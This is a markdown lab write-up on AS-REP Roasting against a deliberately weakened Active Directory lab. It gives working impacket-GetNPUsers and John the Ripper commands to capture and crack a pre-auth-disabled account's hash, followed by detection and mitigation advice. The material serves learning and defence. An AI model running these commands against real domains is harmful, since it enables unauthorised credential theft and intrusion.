# 03 - AS-REP Roasting

## What It Exploits
Kerberos normally requires a user to prove they know their password before the domain controller issues them anything — this is called "pre-authentication." Some accounts have this protection explicitly disabled (often for legacy application compatibility). For those accounts, an attacker can request Kerberos authentication data with **no credentials at all** — just knowledge of the username. The response is encrypted with that account's password hash, which can then be cracked completely offline.

## Prerequisites
- Knowledge of a target username with "Do not require Kerberos preauthentication" enabled (`svc-legacy`, configured in the lab build)
- Network access to the DC's Kerberos port (88)
- No valid domain credentials strictly required, though querying via an existing low-priv account (`alice.jones`) makes it easy to discover which accounts are vulnerable

## Attack Steps

Request AS-REP hashes for any pre-auth-disabled accounts and save for cracking:
```bash
impacket-GetNPUsers corp.local/alice.jones:'Password@123' -dc-ip 192.168.56.10 -request -outputfile asrep_hashes.txt
```

Confirm the hash was captured:
```bash
cat asrep_hashes.txt
```
Output begins with `$krb5asrep$23$svc-legacy@CORP.LOCAL:...` — this is the crackable material.

Crack it offline:
```bash
john --format=krb5asrep asrep_hashes.txt --wordlist=/usr/share/wordlists/rockyou.txt
john --show --format=krb5asrep asrep_hashes.txt
```

Result: `svc-legacy`'s password was recovered from the rockyou wordlist, since the lab deliberately used a weak password to demonstrate the attack.

## Screenshots
![AS-REP Roasting Configuration](../../screenshots/SC_07-AS-REP_Roasting.png)
![AS-REP Roasting hash capture](../../screenshots/SC_10-Finding_AS_REP_acc.png)
![Cracked password](../../screenshots/SC_11-Cracking_Pass_svg-legacy.png)

## Impact
An attacker with **no valid domain credentials whatsoever** — just knowledge that the `svc-legacy` account exists — recovered its plaintext password. This is more dangerous than Kerberoasting in one specific way: it requires zero authentication to even attempt, making it usable in the very earliest stage of an attack, before any foothold exists.

## Detection
- **Event ID 4768** (Kerberos TGT request) with no corresponding prior authentication — a request for a ticket where pre-auth was skipped stands out from normal logon patterns.
- Periodic audits of accounts with the "Do not require Kerberos preauthentication" flag set are the most reliable way to catch this exposure before it's exploited, since the attack itself generates relatively quiet log activity.

## Mitigation
- Ensure **"Do not require Kerberos preauthentication"** is disabled for all accounts unless there's a specific, documented legacy compatibility reason.
- Regularly audit AD for accounts with this flag set (`Get-ADUser -Filter {DoesNotRequirePreAuth -eq $true}` in PowerShell).
- Enforce strong password policies domain-wide so that even if an AS-REP hash is captured, it resists offline cracking.
